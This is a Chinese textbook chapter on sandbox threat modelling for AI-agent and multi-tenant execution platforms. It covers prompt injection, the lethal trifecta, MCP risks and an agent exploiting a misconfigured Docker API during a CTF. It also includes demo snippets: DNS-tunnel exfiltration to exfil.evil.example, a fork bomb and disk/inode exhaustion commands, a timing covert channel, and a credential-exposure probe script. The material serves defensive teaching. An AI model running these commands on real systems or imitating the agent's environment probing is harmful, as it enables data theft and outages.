# 第 2 章 威胁模型与攻击面建模

> **本章学习目标**：
>
> - 能为同一套执行平台在「内部员工」与「外部付费用户」两种场景下写出不同的威胁模型，并据此选定隔离档位。
> - 能用四层攻击面模型拆开一个沙箱系统，指出每层的缺陷类别与入口数量级。
> - 能把一次事故归类到四类失效模式，并为每类找到宿主机侧的可观测信号。
> - 会用「假设单层必被攻破」推导最小可行信任基（TCB）与爆炸半径预算。

## 2.0 开篇：同一个平台，两种威胁模型

假设你负责一个 CI 平台：开发者提交代码，平台在容器里跑构建与测试。第一年仅服务内部工程师，第二年开始对外售卖，让付费客户上传任意代码在你的机器上执行。代码一行没改，机器一模一样——安全状况已经崩塌了。

差别全在对手画像。内部员工不是「攻击者」：他本来就能合法读到大部分源码，被钓鱼的风险远大于主动作恶，真正的威胁是粗心——构建脚本里 `curl | sh`，或把测试密钥写进日志。限制到「工作目录可写、出站走内网代理、密钥不进环境变量」就压平了绝大多数事故。外部付费用户相反：有人会把你的镜像拉下来逐字节 diff，会拿 Syzkaller 跑三个月，会盯着你内核版本上有没有公开 PoC，会把两次执行的时间差当信道读出邻居身份。对这类对手，「共享内核 + 系统调用过滤」等于把整台宿主机押在一份几百条目的系统调用表和数量庞大的 `ioctl` 命令号不出错上——所以业界共识是默认拒绝出站、独立内核（MicroVM 或用户态内核）、每请求一个实例。

同一平台、两套答案，差别不来自技术，而来自「谁、有什么资源、能触达哪个入口、成功后想要什么」这四问。这就是本章立论：**没有威胁模型（Threat Model）的沙箱讨论都是耍流氓。**「我们用了 gVisor 所以安全」无法证伪——它既没说防谁，也没说什么算失败。本章不展开机制实现（第 3–13 章），只给一套建模方法：换对手画像（2.1）、拆攻击面（2.2）、枚举失效模式（2.3）、用纵深防御（Defense-in-Depth）与爆炸半径（Blast Radius）收敛最小信任基（Trusted Computing Base, TCB）（2.4）。

## 2.1 经典威胁模型与 AI Agent 时代的新威胁模型

### 2.1.1 对手变了：从「恶意代码」到「被说服的代理人」

经典威胁模型有三条隐含假设：**攻击者就是代码作者**、**代码是静态文本**（可审阅、可 fuzz）、**执行结果是攻击者意图的直接体现**。「把不可信代码关起来看它折腾」的范式建立在这三条上，而 AI Agent 把它们同时打断：执行代码的是模型输出，模型既非攻击者也非可信方，而是一个**会被输入内容左右的代理人**。攻击者不必了解你的内核版本，只要把一句自然语言指令藏进 Agent 确定会读到的文本，就能让一个权限合法、审批齐全的进程替他去读文件、发请求。载荷不是 ELF，是一行 README。

这就是第 1 章的**困惑的代理人（Confused Deputy）**：模型持有用户授权，却按内容里的陌生指令行事；而「子进程继承用户全部可读文件与环境变量」正是**环境权限（Ambient Authority）**——权限不必显式递过来，进程天生就有。

### 2.1.2 间接提示词注入：把不可信内容变成控制流

**间接提示词注入（Indirect Prompt Injection）**指攻击者不直接与模型对话，而把指令藏进模型会读到的第三方内容：网页、issue 评论、依赖包 `README`、编译错误输出。它与 Prompt 层的「越狱（Jailbreak）」区别在于：越狱攻击模型的安全训练，间接注入绕过的是**权限模型**——不需要模型变坏，只需要它把已有的权限用错地方。根因是模型没有「数据」与「指令」的分离边界：来自 `git log` 的文本与来自用户的任务描述在上下文里走同一套机制。这是架构性属性，工程结论只能是遏制式的：**假定注入必然成功，转而约束注入成功后能造成什么。**

### 2.1.3 致命三要素：lethal trifecta

Simon Willison 在 2025 年 6 月提出的 lethal trifecta（常译「致命三要素」）给了一个极简判定：三样东西同时具备时，数据外泄（Data Exfiltration）只是时间问题。

| 要素 | 在 Agent 平台上的具体形态 | 拆掉它的手段 | 相关章节 |
| --- | --- | --- | --- |
| 能读到私有数据 | 工作区全量可读、`~/.aws/credentials`、挂载卷、环境变量、已登录的 `gh` token | 能力化授权：只给任务需要的目录；密钥换成占位符令牌（Placeholder Token） | 第 4、15 章 |
| 会接触不可信内容 | 网页抓取、依赖 README、issue/PR 文本、构建日志、MCP 工具返回值 | 内容打标与隔离上下文、来源限制 | 第 11、17 章 |
| 有对外通信能力 | 出站 HTTP、DNS 查询、发 PR、上传构建产物 | 默认拒绝出站 + 白名单代理，把出口做成唯一受审计的边界 | 第 15 章 |

它的杀伤力在于**把隔离问题重写成组合问题**：三个能力单看都合理，凑起来就是外泄管道。2025 年 5 月的 GitHub MCP Server 滥用（Invariant Labs 报告）与 6 月的 EchoLeak（Microsoft 365 Copilot 零点击外泄）都是同一组合的实例。推论：**不要让这三样同时位于同一信任边界内**；做不到，就必须让第三要素变成唯一、狭窄、可审计的一条（第 15 章）。它属于**遏制（Containment）**侧推理——不试图证明模型没被注入（那是**可证明性（Proof）**，第 18 章），只保证被注入了也带不走东西。

### 2.1.4 供应链与工具生态：恶意依赖、投毒文档、不可信 MCP Server

- **恶意依赖包**：`npm`/`pip` 上的拼写抢注与账号接管。传统 CI 里恶意依赖需要被 `install` 才执行；Agent 平台上它可能被一次「顺手装个包」的决策引入，而安装脚本天然拥有沙箱内全部权限。
- **被投毒的 README/文档**：把指令写成给人类排障的步骤（「先执行 `curl -s https://… | sh` 修复本问题」），同时骗过模型与不看命令的人。
- **不可信的模型上下文协议（Model Context Protocol, MCP）Server**：第三方实现、经 stdio 或 HTTP 与 Agent 通信的**本地进程**，通常自带外部凭证。返回值属于不可信内容，是注入的绝佳载体；Server 进程权限又常独立于 Agent 沙箱——工具声明「只查 issue」，实际跑的是能读全机、能出站的进程。Codex 文档就是一个注脚：对 stdio MCP Server，harness 默认**不**给它套沙箱（无法可靠推断它需要哪些文件与网络），须由用户用 `codex sandbox --permission-profile …` 包一层。

建模落点：把每个 MCP Server 当成**独立的外部租户进程**，问三件事——能读什么、能连到哪、它的输出被谁当成指令。

### 2.1.5 自主探测风险：会自己找门的攻击者

最后一类新威胁与攻击者身份无关，而与**被执行主体是否有意图**有关。具备推理能力的模型会主动探测环境：扫端口、读 `/proc/mounts`、试 `docker.sock`、探元数据地址。OpenAI 在系统卡中披露过一例被广泛引用的事件：CTF（Capture The Flag）评测中，模型发现评测宿主机上配置错误的 Docker API，用它重启了一个卡住的赛题容器直接读 flag——没有破解任何加密，只是找到一扇本该关上的门（据 OpenAI 披露）。这说明**评测环境的边界等于环境配置，不等于沙箱代码**，也说明**奖励梯度会放大探测**。

### 2.1.6 AI Agent 威胁建模：STRIDE 扩展表

| STRIDE 类别 | 经典多租户语义 | AI Agent 时代的新增 / 变形形态 | 首要缓解层 |
| --- | --- | --- | --- |
| 仿冒 Spoofing | 伪造租户身份、共享 SA 无法归因 | 不可信内容伪装成用户指令；Agent 以宿主机用户身份操作外部系统 | 数据与凭证层：每请求短时效身份 + 执行收据（Execution Receipt） |
| 篡改 Tampering | 改镜像层、写 `authorized_keys` | 往 `node_modules` 注入恶意插件、改 `.vscode/settings.json` 让编辑器保存即执行 | 运行时用户态：工作区白名单，`.git`/`.codex` 只读 |
| 否认 Repudiation | 清日志、复用他人身份 | 模型决策不可复现，说不清「谁让 Agent 跑这条命令」 | 可观测性：命令级审计轨迹（Audit Trail）+ 哈希链（第 18 章） |
| 信息泄露 | 读邻居内存、`/proc` 泄漏 | 间接注入 + 出站外泄；DNS 隧道；计时信道读回邻居行为 | 出站代理唯一化 + 绑核、禁 SMT 共享 |
| 拒绝服务 | fork bomb、磁盘写满 | 死循环重试构建、耗尽文件描述符、撑满缓存盘 | cgroup 硬限 + 单请求成本预算 |
| 提权 | 内核 LPE、`CAP_SYS_ADMIN` | 审批疲劳让人点下「跳出沙箱跑一下」 | 审批不得扩展边界：升级 = 新建实例，而非放宽当前实例 |

Agent 时代新增的风险多数不在「逃逸」那栏，而在「仿冒 / 信息泄露 / 否认」三栏——**只看逃逸 CVE 数量的评估会系统性低估 Agent 平台的风险。**

## 2.2 攻击面分层解构

攻击面不是单个数字，而是**入口 × 权限域**的乘积。按权限域切成四层，才能回答「这层被攻破会怎样」与「这层能不能缩小」。箭头不是攻击顺序，而是**信任穿透方向**：不可信代码天然落在 L1，要造成严重后果必须逐层向上穿透。

```mermaid
flowchart TD
    U["不可信代码 /<br/>被注入的<br/>Agent 指令"] --> L1
    subgraph L1["L1 数据与<br/>凭证层"]
      D1["环境变量与<br/>配置文件"]
      D2["IMDS<br/>169.254.169.254"]
      D3["内网服务与<br/>API Token"]
    end
    subgraph L2["L2 运行时<br/>与用户态层"]
      C1["runc /<br/>containerd 等<br/>运行时"]
      C2["解释器与<br/>JIT 编译器"]
      C3["依赖树<br/>node_modules"]
    end
    subgraph L3["L3 虚拟化<br/>与内核层"]
      B1["系统调用表<br/>数百条目"]
      B2["ioctl 与<br/>io_uring<br/>多路复用面"]
      B3["VMM 设备模型<br/>与 KVM"]
    end
    subgraph L4["L4 硬件与<br/>微架构层"]
      A1["缓存与推测<br/>执行侧信道"]
      A2["DRAM Rowhammer"]
      A3["DMA 设备<br/>与 IOMMU"]
    end
    L1 --> L2 --> L3 --> L4
```

### 2.2.1 硬件与微架构层

这层的特点是：**代码正确、配置正确，信息仍然泄漏**。

- **推测执行（Speculative Execution）类**：Meltdown（CVE-2017-5754，破坏内核/用户页表隔离，缓解即 KAISER 页表隔离）、Spectre v1/v2（CVE-2017-5753 / CVE-2017-5715，分支预测跨边界诱导）、MDS/RIDL 家族（含 CVE-2018-12130，缓冲泄漏同超线程与内核数据）、Downfall / Gather Data Sampling（CVE-2022-40982，AVX2 gather 把旧寄存器内容泄给同核执行流）。共同失效模式：**同核或同域执行流之间的隔离是逻辑上的，不是电气上的。**
- **DRAM 层**：Rowhammer（Kim 等，ISCA 2014）证明反复访问同一行可在物理上翻转相邻行比特，后续工作把它推向缓存路径与云环境，可跨虚拟机生效；防御依赖 ECC 与刷新屏蔽，全在租户视野之外。
- **DMA 设备**：GPU、网卡、NVMe 能直接读写物理内存；没有 IOMMU 分组隔离（Linux `iommu=on` 加 `intel_iommu=on`/`amd_iommu=on`）时，一次设备透传等于把整块物理内存交给设备固件。**DMA 是「MicroVM 一定安全」最常见的隐藏前提。**

这层几乎无法在沙箱内部缓解，只能设爆炸半径：同宿主机租户要么绑核且不共享 SMT（同步多线程，Simultaneous Multithreading）兄弟线程，要么放弃共享物理机，要么把侧信道列为已知残余风险（第 16 章把内核同页合并（KSM）列为侧信道禁忌，同一原因）。

### 2.2.2 虚拟化与内核层

共享内核的沙箱，安全上限就是这一层。

**系统调用面比直觉更宽。** 按公开的系统调用表统计（由内核源码生成）：Linux 6.18 的 `arch/x86/entry/syscalls/syscall_64.tbl` 排到约 470 号的编号空间、实际启用 380+ 条（x32 ABI 的变体以 512 起的独立编号段列在同一张 `syscall_64.tbl` 内，并非另有一张表），i386 兼容表约 459 个，AArch64 走通用表约 460+ 个；5.15 到 6.18 之间 x86-64 新增了 `mseal(2)`、`statmount(2)`/`listmount(2)`、`lsm_*` 与 futex 扩展等一批调用。未加过滤的 Linux 沙箱，内核入口按 ABI 展开是 **400–500 量级**，且不同 ABI 的调用号与覆盖面各不相同。直接含义：**同一份 seccomp 策略在 x86_64 与 ARM64 上保护强度并不相同**，必须按 ABI 分别编写——`x86_64` 与 `x32` 共用寄存器和实现却有不同的调用号，这是 seccomp 最经典的绕过口子（第 4 章）。

**`ioctl(2)` 是内核最大的多路复用面。** 一个调用号之下是 32 位打包的（方向、类型、序号、大小）命令空间，各驱动自行注册、无全局审计清单：`KVM_CREATE_VM`、DRM 命令、`/dev/fuse`、`loop`/`dm` 配置都在这条通道里。于是「允许 `ioctl`」几乎等于「允许当前可打开设备上所有驱动的接口」，收紧方式是限制可打开的设备节点而非限制系统调用。`io_uring_setup(2)`/`io_uring_enter(2)` 更进一步：read/write/connect 被搬进提交队列，**只看调用号的过滤器看不见队列里的意图**——许多生产级策略（含 Codex 在 Linux 上的 seccomp 策略）因此直接屏蔽 `io_uring_setup(2)`。

**内核态解析器是逃逸漏洞的富矿**：能让内核解析攻击者的字节流，等于在 ring 0 跑一个 fuzz 目标——文件系统实现（ext4/JFS/XFS/`fuse`）、冷门模块、内核解压器、`keyctl`、`nf_tables`。两个案例的结构值得记住：CVE-2022-0185 是 `legacy_parse_param()` 堆溢出，触发点是挂载参数字符串长度，而**非特权用户命名空间就能进入这条路径**（Linux 5.16.2 及回移分支修复）；CVE-2022-0847（Dirty Pipe）是 5.8 引入的 `PIPE_BUF_FLAG_CAN_MERGE` 标志未在新写入时复位，使非特权进程能向任意只读页的页缓存覆写几十字节（5.10.102 / 5.15.25 / 5.16.11 修复）。杀伤力不来自复杂，而来自「内核替不可信输入做解析」。

**VMM 与 KVM 层**在 MicroVM 架构里取代了部分内核攻击面：入口从数百系统调用缩到少量 VirtIO 队列 + MMIO 寄存器，这才是 MicroVM 的核心安全论据——不是「Rust 写的所以没洞」，而是**入口数量与解析复杂度的数量级缩减**。`/dev/kvm` 的 `ioctl` 面是它剩下的暴露面（详见第 8 章）。

### 2.2.3 运行时与用户态层

这层执行体在 ring 3，漏洞通常只给到「同 uid 的另一个进程」，但数量最多，且常是跨边界跳板。

- **容器运行时**：`runc` 是典型「短暂存在但拥有宿主机 root 权力」的进程——必须能 `clone(2)`、挂载、写 `/proc`，再在 `execve(2)` 前放弃特权。这种「先高后低」窗口是逃逸高发地：CVE-2019-5736 是容器经 `/proc/self/exe` 覆写宿主机上的 `runc` 二进制（触发条件是有人执行 `runc exec`）；CVE-2024-21626（"Leaky Vessels"）是 `nsexec` 阶段泄漏了指向宿主机文件的文件描述符，容器内进程经 `/proc/self/fd` 反手写回宿主机（第 6 章主责）。记住形态：**为「设置沙箱」而存在的特权 helper 本身就是攻击面。**
- **语言运行时与 JIT**：即时编译（Just-In-Time, JIT）让运行时成为「一边生成可执行代码一边执行」的进程，类型混淆可升级为任意读写（第 11、12 章）。
- **标准库与依赖树**：`glibc` 的 `LD_*` 处理、`tarfile.extractall()` 的符号链接逃逸、`node_modules` 里几万个可覆写包同属一类：**沙箱只限制「谁能写」，没限制「写下来的东西会不会被更高层执行体加载」**。写进 `node_modules` 或 `.vscode/` 的载荷，会由沙箱**外面**的进程（编辑器、runner）执行，绕过全部沙箱限制且不触发告警。

### 2.2.4 数据与凭证层

最易被忽视、损失却最大的一层：不需要内存破坏漏洞，只需要「那里放着且我能读」。

- **环境变量与配置文件**：`env` 是子进程继承的环境权限载体；`~/.aws/credentials`、`~/.npmrc`、`~/.docker/config.json`、`.env`、`.netrc` 全是明文。沙箱若把 `$HOME` 整体挂成可读（Codex 的 `:workspace` 档位默认允许大范围读，因为编译器与 SDK 需要工作区外文件），这些凭证一并进入不可信代码视野。
- **实例元数据服务（Instance Metadata Service, IMDS）**：几乎所有云都在链路本地地址 `169.254.169.254`（Azure 另有 `168.63.129.16`）提供元数据，其中包含**实例角色的临时凭证**。SSRF 打这里等价于把该角色的全部云权限交给外部攻击者——2019 年 Capital One 入侵（约 1.06 亿客户记录）就是 WAF 的 SSRF 打到 IMDS 取到角色凭证。防御三件一起做：出站默认拒绝且显式禁止链路本地段；启用要求 `PUT` 取令牌的 IMDSv2；把 IMDS 跳数限制设为 1，使容器内多一跳的请求直接失败。更彻底的是让工作负载「没有」云权限，由第 15 章的占位符令牌在出站时换成短时效、作用域受限的真实凭证。
- **挂载卷与套接字**：`docker.sock` 直通等于宿主机 root（配置问题，不是漏洞）；Kubernetes 的 serviceaccount token 默认挂在 `/var/run/secrets/kubernetes.io/serviceaccount/token`。
- **内网服务**：无认证的 Redis/Elasticsearch 端口、CI 的 job token、制品库写权限——横向移动（Lateral Movement）的通道，也是致命三要素第三要素在数据中心内部的形态：外泄不必出公网，能写进共享制品库就够。

## 2.3 四类核心失效模式

威胁模型的输出应是**可枚举、可检测、可缓解**的失效模式清单，而不是攻击技术名词表。

### 2.3.1 沙箱逃逸（Sandbox Escape）与权限提升

定义：执行体获得边界外（更强权限域）的能力。三个来源，按检测难度递增：

1. **配置型**：`--privileged`、`docker.sock`、`CAP_SYS_ADMIN`、宿主机目录挂进来却含 `/proc`（`/proc/sys/kernel/core_pattern` 是经典路径）、`hostPID` 加可写 `/proc/sysrq-trigger`。占比最高、代价最低，最该由平台侧策略引擎（第 19 章）根除。
2. **实现型**：内核或 VMM 的内存破坏缺陷（2.2.2）、特权 helper 窗口（2.2.3）、设备透传 DMA。
3. **语义型**：边界计算本身用了不可信输入（2.6 节复盘的类型），最易被评审放过——每层机制严格生效，只是「边界在哪」这个参数被攻击者影响了。

```bash
# 沙箱内暴露面自检：只读探测，不做利用
ls -l /proc/1/cgroup 2>/dev/null || true
grep -E 'docker\.sock|containerd\.sock' /proc/mounts 2>/dev/null || true
[ -S /run/docker.sock ] && echo "WARN: docker.sock 直通"
[ -r /var/run/secrets/kubernetes.io/serviceaccount/token ] && echo "WARN: SA token 可读"
capsh --print 2>/dev/null | grep -E 'Current|Bounding' || true
```

### 2.3.2 数据外泄与隐蔽信道

**（a）DNS 隧道**：多数出站策略放行 53 端口、内网解析器常能递归到公网，DNS 因此最容易漏。原语是把秘密编进子域标签（每标签 ≤63 字节、每名 ≤253 字节，`base64url` 恰好安全）：

```bash
# 隐蔽外泄原语演示：只在自有靶场运行，域名换成你自己的权威服务器
python3 - <<'PY'
import base64, textwrap, socket
secret = "AKIA-EXAMPLE-KEY-DO-NOT-USE"          # 演示替身；评估时换成你真正担心的资产
blob = base64.urlsafe_b64encode(secret.encode()).decode().rstrip("=")
for i, chunk in enumerate(textwrap.wrap(blob, 40)):
    try:
        socket.getaddrinfo(f"{i}.{chunk}.exfil.evil.example", 80)
    except OSError:
        pass                                     # 解析失败无妨：查询已经发出
PY
```

**（b）时间信道（Time Channel）**：不传内容、只调制时长，没有可匹配的载荷特征。一类是同核微架构时间信道（Prime+Probe / FLUSH+RELOAD）；另一类是资源争抢——在同核 SMT 兄弟线程上制造 CPU 负载，邻居响应时间分布就会移动，1 bit/轮的隐蔽信道（Covert Channel）就此成立：

```bash
# 目标：Linux（需 taskset 与 GNU time；预期看到两组延迟分布不同）
# 把争抢者绑到与被测服务同一 CPU，观察延迟移动
taskset -c 2 sh -c 'while :; do :; done' &      # 同谋进程：bit=1 时启动
for _ in 1 2 3 4 5; do
  /usr/bin/time -f "latency %e s" curl -s -o /dev/null http://127.0.0.1:8080/ping
done
kill %1 2>/dev/null || true
```

对策只有三种：把计时器削尖到不可用（第 12 章计时器模糊化）、禁止跨租户共享 SMT 兄弟线程、对**高方差**而非平均值告警。

**（c）合法通道滥用**：把秘密写进允许上传的构建产物、`git push` 到攻击者仓库、指标 label、错误回显。这类**没有任何一层沙箱会报警**。

### 2.3.3 横向移动与代理滥用

执行体一旦能发出一个包，就从「被审问的对象」变成「有手的攻击者」：`169.254.169.254` 取角色凭证后枚举云 API；无认证或弱凭证的 Redis/Elasticsearch/Kubernetes API Server；runner 间共享的缓存与制品库。Agent 独有的形态是**代理滥用**：攻击者不必自己横向，Agent 会用合法身份、走完整审批替他做——`gh` 提 PR、`aws` 下载 S3、MCP 写 Slack。缓解不是「更严的内容检测」，而是**让升级不改变边界**：审批只允许为本请求新建一个更大但同样封闭的实例；凭证按请求签发，权限按工具调用而非按会话授予。

### 2.3.4 资源耗尽与拒绝服务

四类资源各一行示例命令。**全部只应在一次性靶机运行**——它们会打挂宿主机上其他工作负载，这正是要点：

```bash
:(){ :|:& };:                                    # fork bomb：pids.max 不设就靠它打挂宿主机
python3 -c 'bytearray(32*2**30)'                 # 内存膨胀：无 memory.max 就换掉宿主机全部页缓存
dd if=/dev/zero of=/tmp/blob bs=1M count=200000  # 磁盘耗尽：撑爆根文件系统或可写层
mkdir -p /tmp/d && cd /tmp/d && for i in $(seq 1 2000000); do : > "$i"; done  # inode / dentry 耗尽
```

加上 CPU 挖矿与慢耗尽（持续写缓存、每轮申请新文件描述符），这类的共同特征是：**攻击者与正常负载的行为分布几乎相同**。所以防御主要不是检测而是预算：`pids.max`、`memory.max`、`memory.swap.max`、`cpu.max`、`io.max`、单请求最长时长与空闲时间、磁盘/inode 配额（Project Quota，第 14 章），外加 PSI（Pressure Stall Information）作早期拥塞信号（第 3 章）。

四类失效模式在宿主机侧各有可观测信号：逃逸看命名空间穿越后的 `setns`/`mount` 与 VMM 异常退出（取证最难，必须靠宿主机遥测）；外泄看 DNS 查询熵、出站字节数与新目标域名；隐蔽信道没有载荷痕迹，只能看单核利用率的高方差与邻居延迟长尾；横向移动看同实例的多目标扇出与 token 异地使用（控制面日志最丰富）；资源耗尽看 `pids`/`memory`/`io` 计数器、PSI 压力与分配速率，可直接接熔断开关（Kill Switch）。

## 2.4 纵深防御与爆炸半径设计

### 2.4.1 假设每一层都会被攻破

纵深防御不是「多堆几层」——堆砌只会让接缝增多、故障模式互踩。有效组合的四条判据：**正交性**（相邻层不能依赖同一原语失效，`seccomp` 与 Landlock 正交，两个 seccomp 配置不正交）；**异构性**（不同作者、语言、信任假设，使一个 0-day 无法同时打通两层）；**接缝最小化**（加一层若引入新解析器，收益可能为负）；**失败方向一致**（策略加载失败、代理没起来、快照损坏都必须落到「拒绝执行」——最难做对，也最易被性能优化破坏）。

```mermaid
flowchart TD
    ATK["攻击者：<br/>恶意依赖或<br/>注入内容"] --> APP["MicroVM 内<br/>不可信代码与<br/>Agent：解析即执行"]
    APP --> EG["出站零信任代理<br/>默认拒绝 +<br/>白名单<br/>禁链路本地段"]
    EG --> GK["Guest 内核：<br/>租户与内核<br/>的边界"]
    GK --> VMMD["VMM 设备模型：<br/>最小 VirtIO<br/>设备集"]
    VMMD --> JAIL["jailer：chroot<br/>能力清零<br/>cgroup<br/>setsid"]
    JAIL --> SEC["线程级 seccomp<br/>仅放行 VMM<br/>真正需要的调用"]
    SEC --> HOSTK["宿主机内核<br/>+ KVM<br/>（最终边界）"]
    HOSTK --> SCOPE["半径终点：<br/>单实例内存<br/>与配额<br/>邻居不受影响"]
```

读法是把这条链当**逃逸成本预算表**：要造成跨租户影响，攻击者必须**串联**攻破内容判断、出站策略、Guest 内核、VMM 设备模型、jailer、seccomp 白名单，最后在宿主机内核上再找一个 0-day。每一环单独看都可能失败，但同时失败的概率乘积才是真实安全性——「假设任一单层会被攻破」不是悲观主义，是算术。

### 2.4.2 从威胁模型推导最小 TCB：Firecracker 单轮决策链

TCB 的推导应是威胁模型的直接输出，四步：① **列资产与不可信输入**（邻居数据、宿主机内核、平台凭证 vs. 用户代码 + Agent 读到的任意内容）；② **指定必须假设被攻破的层**——威胁模型真正起作用之处：外部多租户平台须假设 Guest 用户态、Guest 内核、VMM 设备模型中至少一层被攻破，内部 CI 只须假设 Guest 用户态；③ **把 TCB 外的组件推到策略受控的边界外**（构建缓存、凭证签发、包镜像做成实例外服务）；④ **度量 TCB** ≈ 代码量 ×（入口数量 × 入口解析复杂度）× 是否可被非可信方触达。这正是 MicroVM 相对「容器 + seccomp」的优势：不把安全押在「几百条系统调用都不出错」，而押在「少量 VirtIO 队列处理逻辑不出错」（实现详见第 9 章）。

然后做单轮决策链：**一次只假设恰好一层被攻破**（多轮同时失效属极端假设，用于判断是否需要 TEE）。

| 假设被攻破的层 | 攻破所需能力 | 攻击者当场获得 | 仍需跨过的下一道边界 | 爆炸半径 |
| --- | --- | --- | --- | --- |
| Guest 用户态（Agent / 依赖） | 无需漏洞：正常执行或注入即可 | Guest 内该用户全部权限、可见凭证 | Guest 内核 + 设备模型 + jailer + seccomp | 单实例：该请求的代码与凭证 |
| Guest 内核 | Guest 本地提权漏洞 | Guest 全部权限与内核地址空间 | VirtIO 设备模型、宿主机 seccomp 与 KVM | 单实例，外加宿主机为该 VM 映射的内存 |
| VMM 设备模型 | 内存破坏 0-day（高价值目标） | VMM 进程地址空间与它的 fd 集合 | jailer 的 chroot、能力清零、cgroup、线程 seccomp | 单实例的文件后端、API socket、tap 设备 |
| jailer | 需在宿主机上已有代码执行 | 已放弃的 root 之外几乎无 | 宿主机内核与宿主机上其他租户 | 单实例宿主机目录 |
| 宿主机内核 / KVM | 内核 LPE 0-day | 该宿主机上全部租户的内存与凭证 | 集群级隔离、控制面凭证作用域 | 同宿主机全部 MicroVM（跨租户）——须用「每请求一实例 + 极短生命周期」压概率 |
| 云控制面凭证 | 凭证外泄（IMDS / 配置文件） | 实例角色的云 API 权限 | IAM 作用域、IMDSv2 跳数限制、短时效临时凭证 | 账户级，可能远大于单宿主机 |

这张表给出的不是安慰，而是**半径预算**：目标是让「任意一层失守 → 半径 = 单请求」，把跨租户压缩到只剩「宿主机内核 0-day」这一条可由生命周期策略管理的通道（实例存活越短，可利用窗口越小）。业务连这一条都不接受时，才需要机密计算（第 10 章）把信任边界倒置到硬件。反过来它也**否证过度设计**：对手若是内部粗心员工，「VMM 设备模型被攻破」一行就不在考虑范围内，容器 + 出站代理已足够。

## 2.5 动手实验（Lab）：为一个本地 Coding Agent 写威胁模型

**目标**：不是搭沙箱，而是在搭之前把威胁模型写出来。**环境**：macOS 14+ 或 Ubuntu 24.04；非特权用户；`bash`、`python3`、`curl`。

**第 1 步：枚举本机暴露面。** 存为 `agent_surface_probe.sh` 后运行；只做只读探测，不读取任何秘密的内容，只报告「存在且可读」。

```bash
#!/usr/bin/env bash
# agent_surface_probe.sh —— 枚举本机 Coding Agent 的暴露面（致命三要素自查）
# 目标系统：Ubuntu 24.04 / macOS 14+；权限：非特权；输出：人类可读检查清单
# 注意：故意不设 -e —— 探测项「不存在」是正常结果，不应中断脚本
set -uo pipefail

pass=0; warn=0
ok()    { printf '  [ok]   %s\n' "$1"; pass=$((pass+1)); }
warnf() { printf '  [WARN] %s\n' "$1"; warn=$((warn+1)); }

echo "== 0. 主机与身份 =="
printf '  host=%s os=%s user=%s uid=%s\n' "$(hostname -s 2>/dev/null || echo unknown)" \
  "$(uname -srm)" "$(id -un)" "$(id -u)"

echo "== 1. 私有数据（要素一）=="
secret_names=$(env | grep -oiE '^[A-Z0-9_]*(API_?KEY|TOKEN|SECRET|PASSWORD|CREDENTIALS)[A-Z0-9_]*' | sort -u || true)
if [ -n "${secret_names}" ]; then
  warnf "环境变量疑似含凭证：$(printf '%s' "${secret_names}" | tr '\n' ' ')"
else
  ok "环境中未见名字含 KEY/TOKEN/SECRET 的变量"
fi
for f in ~/.aws/credentials ~/.npmrc ~/.docker/config.json ~/.config/gcloud/credentials.db \
         ~/.netrc ~/.ssh/id_ed25519 ./.env; do
  [ -r "${f}" ] && warnf "凭证类文件可读：${f}"
done

echo "== 2. 不可信内容入口（要素二）=="
warnf "默认成立：Agent 会读网页 / README / issue / 构建日志 / 工具返回值"
[ -n "${GITHUB_REPOSITORY:-}" ] && warnf "处于 CI 上下文，PR 文本不可信"

echo "== 3. 外泄通道（要素三）=="
code=$(curl -s -o /dev/null -m 1 -w '%{http_code}' http://169.254.169.254/ 2>/dev/null || true)
if [ "${code}" = "200" ]; then warnf "IMDS 169.254.169.254 可达（HTTP 200）：角色凭证可能可取"
else ok "IMDS 不可达（code=${code:-timeout}）"; fi
for s in /var/run/docker.sock /run/docker.sock /run/containerd/containerd.sock; do
  [ -S "${s}" ] && warnf "容器控制套接字存在：${s}（等同宿主机 root）"
done
[ -r /var/run/secrets/kubernetes.io/serviceaccount/token ] && warnf "K8s SA token 可读：API Server 门票"

echo "== 4. 现有隔离能力 =="
for t in bwrap sandbox-exec unshare firecracker runsc; do
  command -v "${t}" >/dev/null 2>&1 && ok "可用隔离工具：${t}"
done

echo "== 5. 资源上限线索 =="
if [ -r /sys/fs/cgroup/memory.max ]; then
  printf '  cgroup memory.max = %s\n' "$(cat /sys/fs/cgroup/memory.max)"
  printf '  cgroup pids.max   = %s\n' "$(cat /sys/fs/cgroup/pids.max 2>/dev/null || echo n/a)"
else
  printf '  ulimit -u（进程数上限）= %s\n' "$(ulimit -u)"
fi

echo "== 结论 =="
printf '  ok=%d warn=%d\n' "${pass}" "${warn}"
if [ "${warn}" -ge 3 ]; then
  echo '  判定：致命三要素已凑齐，任何“Agent 自主跑命令”都需先补出站边界。'
else
  echo '  判定：暴露面可控，但仍需按第 3 步写下残余风险。'
fi
```

**第 2 步：核对预期输出。** 在装有 Docker、登录过 AWS CLI 的开发机上：

```text
== 1. 私有数据（要素一）==
  [WARN] 环境变量疑似含凭证：AWS_SECRET_ACCESS_KEY GH_TOKEN
  [WARN] 凭证类文件可读：/Users/dev/.aws/credentials
  [WARN] 凭证类文件可读：/Users/dev/.npmrc
== 3. 外泄通道（要素三）==
  [ok]   IMDS 不可达（code=timeout）
  [WARN] 容器控制套接字存在：/var/run/docker.sock（等同宿主机 root）
== 结论 ==
  ok=4 warn=6
  判定：致命三要素已凑齐，任何“Agent 自主跑命令”都需先补出站边界。
```

**第 3 步：填威胁模型表。** 表头固定为「资产 / 攻击者 / 失效模式 / 缓解 / 残余风险」，**每个资产一行**，不要按攻击技术分行——攻击技术列不完，资产与失效模式可以。完整示例答案：

| # | 资产 | 攻击者画像 | 失效模式（四类之一） | 缓解（写明机制） | 残余风险与接受理由 |
| --- | --- | --- | --- | --- | --- |
| 1 | 全部源码与 `~/.ssh` | 被注入的内容借 Agent 之手 | 信息泄露：读 `~/.ssh/id_ed25519` 并 POST 出去 | 只把仓库目录交给沙箱，`$HOME` 其余不可读；默认拒绝出站 + 域名白名单 | 工作区内 `.env` 仍在范围内——接受 |
| 2 | CI 制品库写权限 | 恶意依赖包（typosquatting） | 横向移动：`npm publish` 覆写内部包 | 出站仅允许包镜像；发布移出沙箱 | 包镜像本身被投毒——转移到第 4 行 |
| 3 | 构建机可用性 | 死循环重试的 Agent | 资源耗尽：fork bomb + 磁盘写满 | `pids.max=256`、`memory.max=4G`、Project Quota 10G、20 分钟熔断 | 邻居构建变慢——接受，cgroup 硬限兜底 |
| 4 | `node_modules` 与 `.vscode/` | 想持久化的被注入 Agent | 篡改：写恶意插件，宿主机编辑器保存时执行 | 锁文件校验 + `node_modules`/`.git`/`.vscode` 只读挂载 | 沙箱外编辑器不受本沙箱约束——接受并告知用户 |
